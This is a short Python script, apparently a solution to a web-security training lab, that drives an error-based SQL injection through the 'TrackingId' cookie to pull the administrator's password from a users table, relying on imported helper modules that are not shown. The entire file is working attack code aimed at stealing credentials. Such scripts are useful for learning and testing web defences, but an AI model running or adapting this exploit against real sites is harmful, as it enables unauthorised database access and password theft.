#!/usr/bin/env python3
from lib.sqli import error
from lib.client import Target

EXPR = "SELECT password FROM users WHERE username='administrator'"


def make_inject(target: Target) -> error.Inject:
    def inject(payload: str) -> str:
        return target.get("/", inject={"TrackingId": payload}).text
    return inject


def main() -> None:
    args = error.arg_parser().parse_args()
    with Target.from_url(args.url, session=args.session) as target:
        error.solve(target, make_inject, EXPR)


if __name__ == "__main__":
    main()
